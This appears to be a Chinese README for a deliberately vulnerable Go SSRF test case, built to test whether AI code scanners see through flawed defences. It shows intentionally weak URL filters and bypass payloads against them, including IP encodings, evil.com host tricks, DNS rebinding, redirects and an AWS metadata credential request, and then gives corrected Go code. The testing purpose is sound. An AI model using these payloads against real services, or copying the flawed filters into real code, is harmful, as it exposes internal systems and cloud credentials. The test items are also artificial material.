# Golang SSRF测试用例 02 - 有防护但可绕过

## 📋 用例概述

**漏洞类型**: 服务端请求伪造 (SSRF - Server-Side Request Forgery)
**防护状态**: ⚠️ 有防护但可绕过
**业务场景**: API代理服务
**Sink点**: `http.Client.Do()` - HTTP请求
**危险等级**: 🔴 高危（内网访问、数据泄露）

## 🎯 测试目标

本测试用例旨在验证AI代码扫描工具是否能够：
1. ✅ 检测到SSRF漏洞
2. ✅ 识别现有防护措施的存在
3. ✅ 分析防护措施的不足之处
4. ✅ 提供具体的绕过方法
5. ❌ **不因看到防护代码就误判为安全**

## 🏗️ 架构设计

```
main.go (路由和服务初始化)
    ↓
internal/handler/proxy_controller.go (handler层 - 入口点)
    ↓ 接收HTTP请求 (url, method, timeout 参数)
internal/service/proxy_service.go (服务层 - ⭐ 主要防护代码)
    ↓ URL验证和过滤（但不完善）
internal/util/http_client.go (工具层 - Sink点)
    ↓ http.Client.Do() 发起请求 [SINK]
internal/model/request.go (数据模型)
```

## 🔍 防护措施与绕过方法

### 防护 1: 私有IP黑名单

**位置**: `service/proxy_service.go:128`

**实现**:
```go
func isPrivateIP(ip string) bool {
    privateRanges := []string{
        "10.",
        "172.16.",
        "192.168.",
        "localhost",
    }

    for _, prefix := range privateRanges {
        if strings.HasPrefix(ip, prefix) {
            return true
        }
    }
    return false
}
```

**缺陷**: 不完整的私有IP范围，简单的字符串前缀匹配

**绕过方法**:
```bash
# 1. 使用未被过滤的私有IP段
POST /api/proxy/fetch
{
  "url": "http://172.17.0.1/",     # 172.16-31 才是私有段
  "method": "GET"
}

# 2. 使用 127.0.0.1 的变体
{
  "url": "http://127.1/"            # 短格式，等同于 127.0.0.1
}
{
  "url": "http://0x7f000001/"       # 十六进制
}
{
  "url": "http://2130706433/"       # 十进制
}

# 3. 使用 IPv6
{
  "url": "http://[::1]/"            # IPv6 localhost
}
{
  "url": "http://[::ffff:127.0.0.1]/"  # IPv4映射
}

# 4. 使用 0.0.0.0
{
  "url": "http://0.0.0.0:8080/"
}
```

### 防护 2: 协议白名单

**位置**: `service/proxy_service.go:156`

**实现**:
```go
func isAllowedProtocol(url string) bool {
    return strings.HasPrefix(url, "http://") ||
           strings.HasPrefix(url, "https://")
}
```

**缺陷**: 大小写敏感，只检查前缀

**绕过方法**:
```bash
# 1. 使用大写或混合大小写
POST /api/proxy/fetch
{
  "url": "HTTP://192.168.1.1/"
}
{
  "url": "hTTp://192.168.1.1/"
}

# 2. URL编码绕过（某些情况）
{
  "url": "http%3A%2F%2F192.168.1.1%2F"  # 如果代码在检查前解码
}
```

### 防护 3: 域名白名单

**位置**: `service/proxy_service.go:178`

**实现**:
```go
func isAllowedDomain(url string) bool {
    allowedDomains := []string{
        "api.example.com",
        "cdn.example.com",
        "trusted.com",
    }

    for _, domain := range allowedDomains {
        if strings.Contains(url, domain) {  // 危险！使用Contains
            return true
        }
    }
    return false
}
```

**缺陷**: 使用 `Contains` 而非精确匹配

**绕过方法**:
```bash
# 1. 在路径中包含白名单域名
POST /api/proxy/fetch
{
  "url": "http://evil.com/api.example.com/path"
}

# 2. 在查询参数中包含
{
  "url": "http://evil.com/?redirect=api.example.com"
}

# 3. 使用@符号
{
  "url": "http://api.example.com@evil.com/"
}
# 实际请求发送到 evil.com

# 4. 使用子域名
{
  "url": "http://api.example.com.evil.com/"
}
```

### 防护 4: URL解析验证

**位置**: `service/proxy_service.go:201`

**实现**:
```go
func validateURL(urlString string) error {
    parsedURL, err := url.Parse(urlString)
    if err != nil {
        return err
    }

    // 检查主机名
    host := parsedURL.Hostname()
    if isPrivateIP(host) {  // 只检查解析后的hostname
        return errors.New("private IP not allowed")
    }

    return nil
}
```

**缺陷**:
- 未检查IPv6
- 未检查端口
- 未检查DNS解析结果
- 未防护DNS重绑定

**绕过方法**:
```bash
# 1. IPv6未被检查
POST /api/proxy/fetch
{
  "url": "http://[::1]/admin"
}

# 2. DNS重绑定
# 第一步：设置DNS记录，首次解析返回公网IP（通过检查）
# 第二步：TTL到期后，DNS返回内网IP（实际请求）
{
  "url": "http://rebind.attacker.com/"
}

# 3. 使用重定向
{
  "url": "http://evil.com/redirect-to-internal"
}
# evil.com返回302重定向到内网地址
```

### 防护 5: 端口限制

**位置**: `service/proxy_service.go:225`

**实现**:
```go
func isAllowedPort(urlString string) bool {
    parsedURL, _ := url.Parse(urlString)
    port := parsedURL.Port()

    // 如果没有指定端口，默认通过
    if port == "" {
        return true
    }

    allowedPorts := []string{"80", "443", "8080"}
    for _, allowed := range allowedPorts {
        if port == allowed {
            return true
        }
    }
    return false
}
```

**缺陷**: 允许常见端口，仍可访问内网服务

**绕过方法**:
```bash
# 使用允许的端口访问内网服务
POST /api/proxy/fetch
{
  "url": "http://192.168.1.1:8080/admin"  # 8080在白名单中
}
{
  "url": "http://192.168.1.1:443/internal"  # 443在白名单中
}
```

## 🧪 完整的绕过测试用例

### 测试 1: IP变体绕过
```bash
# 十六进制IP
POST /api/proxy/fetch
{
  "url": "http://0x7f000001:8080/admin",
  "method": "GET"
}

# 预期：访问到 127.0.0.1:8080/admin
```

### 测试 2: IPv6绕过
```bash
# IPv6 localhost
POST /api/proxy/fetch
{
  "url": "http://[::1]/internal-service",
  "method": "GET"
}

# 预期：访问到内网服务
```

### 测试 3: 域名白名单Contains绕过
```bash
# 在路径中包含白名单域名
POST /api/proxy/fetch
{
  "url": "http://evil.com/trusted.com/path",
  "method": "GET"
}

# 或使用@符号
{
  "url": "http://trusted.com@evil.com/",
  "method": "GET"
}

# 预期：实际请求发送到 evil.com
```

### 测试 4: 短格式IP绕过
```bash
POST /api/proxy/fetch
{
  "url": "http://127.1:8080/admin",
  "method": "GET"
}

# 预期：访问到 127.0.0.1:8080/admin
```

### 测试 5: 云元数据访问
```bash
# AWS元数据（IP未被完全过滤）
POST /api/proxy/fetch
{
  "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
  "method": "GET"
}

# 预期：获取AWS凭证
```

### 测试 6: 协议大小写绕过
```bash
POST /api/proxy/fetch
{
  "url": "HTTP://192.168.1.1/admin",
  "method": "GET"
}

# 预期：通过协议检查，访问内网
```

### 测试 7: DNS重绑定
```bash
# 使用特制域名
POST /api/proxy/fetch
{
  "url": "http://rebind.attacker.com/",
  "method": "GET"
}

# DNS第一次解析：返回公网IP（通过验证）
# DNS第二次解析：返回内网IP（实际请求）
```

### 测试 8: 重定向绕过
```bash
POST /api/proxy/fetch
{
  "url": "http://public-site.com/redirect",
  "method": "GET"
}

# public-site.com返回:
# HTTP/1.1 302 Found
# Location: http://192.168.1.1/admin

# 如果未验证重定向目标，可访问内网
```

## 📊 风险评估

| 风险维度 | 等级 | 说明 |
|---------|------|------|
| 内网访问 | 🔴 严重 | 防护可绕过，仍可访问内网 |
| 云凭证泄露 | 🔴 严重 | 可访问云元数据服务 |
| DNS重绑定 | 🔴 严重 | 未防护DNS重绑定攻击 |
| 防护有效性 | 🔴 严重 | 所有防护措施均可绕过 |

## 🛡️ 错误的防护方法分析

### ❌ 错误 1: 不完整的IP黑名单
```go
// 只过滤部分私有IP段
privateRanges := []string{
    "10.",           // ✓ 10.0.0.0/8
    "172.16.",       // ✗ 只过滤 172.16.x.x，遗漏 172.17-31.x.x
    "192.168.",      // ✓ 192.168.0.0/16
    // 遗漏：
    // - 127.0.0.0/8 (localhost)
    // - 169.254.0.0/16 (link-local)
    // - IPv6私有地址
}
```

### ❌ 错误 2: 字符串前缀匹配
```go
// 无法检测IP变体
if strings.HasPrefix(ip, "127.") {  // 只能检测 "127."
    // 无法检测:
    // - 127.1 (短格式)
    // - 0x7f000001 (十六进制)
    // - 2130706433 (十进制)
}
```

### ❌ 错误 3: Contains匹配域名
```go
// 可以被路径或参数绕过
if strings.Contains(url, "trusted.com") {
    // "http://evil.com/trusted.com" 也会通过！
}
```

### ❌ 错误 4: 大小写敏感
```go
// HTTP、hTTp等会绕过
if strings.HasPrefix(url, "http://") {
    // 无法检测 "HTTP://", "hTTp://"
}
```

### ❌ 错误 5: 未验证DNS解析结果
```go
// 只检查hostname，不检查IP
host := parsedURL.Hostname()
if isPrivateIP(host) {
    // 如果host是域名，DNS可能解析到私有IP
}
```

## ✅ 正确的修复方法

### 方法 1: 完整的IP验证
```go
import "net"

func isPrivateIP(ip net.IP) bool {
    // 检查所有私有IP范围
    if ip.IsLoopback() {        // 127.0.0.0/8, ::1
        return true
    }
    if ip.IsPrivate() {         // 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16, fc00::/7
        return true
    }
    if ip.IsLinkLocalUnicast() {  // 169.254.0.0/16, fe80::/10
        return true
    }
    if ip.IsLinkLocalMulticast() {
        return true
    }

    // 检查特殊IP
    if ip.String() == "169.254.169.254" {  // AWS/Azure元数据
        return true
    }

    return false
}

func validateURL(urlString string) error {
    parsedURL, err := url.Parse(urlString)
    if err != nil {
        return err
    }

    // 协议白名单（不区分大小写）
    scheme := strings.ToLower(parsedURL.Scheme)
    if scheme != "http" && scheme != "https" {
        return errors.New("only http/https allowed")
    }

    // 解析主机名为IP
    host := parsedURL.Hostname()
    ips, err := net.LookupIP(host)
    if err != nil {
        return err
    }

    // 验证所有解析的IP
    for _, ip := range ips {
        if isPrivateIP(ip) {
            return errors.New("private IP not allowed")
        }
    }

    return nil
}
```

### 方法 2: 严格的域名白名单
```go
func validateDomain(parsedURL *url.URL) error {
    allowedDomains := map[string]bool{
        "api.example.com": true,
        "cdn.example.com": true,
    }

    host := parsedURL.Hostname()

    // 精确匹配，不使用Contains
    if !allowedDomains[host] {
        return errors.New("domain not in whitelist")
    }

    return nil
}
```

### 方法 3: 自定义Dialer防护
```go
func createSecureClient() *http.Client {
    dialer := &net.Dialer{
        Timeout: 5 * time.Second,
    }

    transport := &http.Transport{
        DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
            // 连接时再次验证IP（防DNS重绑定）
            host, _, _ := net.SplitHostPort(addr)
            ip := net.ParseIP(host)

            if ip != nil && isPrivateIP(ip) {
                return nil, errors.New("private IP blocked at dial")
            }

            return dialer.DialContext(ctx, network, addr)
        },
    }

    return &http.Client{
        Transport: transport,
        Timeout:   10 * time.Second,
        CheckRedirect: func(req *http.Request, via []*http.Request) error {
            // 限制重定向
            if len(via) >= 3 {
                return errors.New("too many redirects")
            }

            // 验证重定向目标
            host := req.URL.Hostname()
            ips, _ := net.LookupIP(host)
            for _, ip := range ips {
                if isPrivateIP(ip) {
                    return errors.New("redirect to private IP blocked")
                }
            }

            return nil
        },
    }
}
```

### 方法 4: 双重验证
```go
func FetchURL(urlString string) (string, error) {
    // 第一次验证：请求前
    if err := validateURL(urlString); err != nil {
        return "", err
    }

    // 第二次验证：连接时（使用安全客户端）
    client := createSecureClient()
    resp, err := client.Get(urlString)
    // ...
}
```

## 📁 文件清单

```
golang-ssrf-02/
├── README.md                       # 本文件
├── go.mod                          # Go模块定义
├── main.go                         # 应用入口
└── internal/
    ├── handler/
    │   └── proxy_controller.go     # handler层，接收HTTP请求
    ├── service/
    │   └── proxy_service.go        # ⭐ 服务层，包含不完善的防护代码
    ├── util/
    │   └── http_client.go          # 工具层，http.Client.Do()请求 [SINK点]
    └── model/
        └── request.go              # 请求数据模型
```

## ⚠️ 安全警告

> **本代码仅用于安全测试和教育目的**
>
> - ⚠️ 代码虽有防护但所有防护均可绕过
> - ❌ 切勿将这些防护方法用于生产环境
> - ✅ 用于测试AI工具能否识别不完善的防护

## 🔬 AI扫描工具评估标准

优秀的AI代码扫描工具应该能够：

1. **漏洞检测** (必须)
   - ✅ 仍然检测到SSRF漏洞
   - ✅ 标记为高危风险
   - ❌ **不因看到防护代码就降低风险等级**

2. **防护分析** (必须)
   - ✅ 识别出存在防护措施
   - ✅ 分析每个防护措施的不足
   - ✅ 提供至少3种绕过方法

3. **修复建议** (推荐)
   - ✅ 指出当前防护的根本问题
   - ✅ 提供正确的修复方案

## 🔗 相关测试用例

- **golang-ssrf-01**: SSRF无防护版本
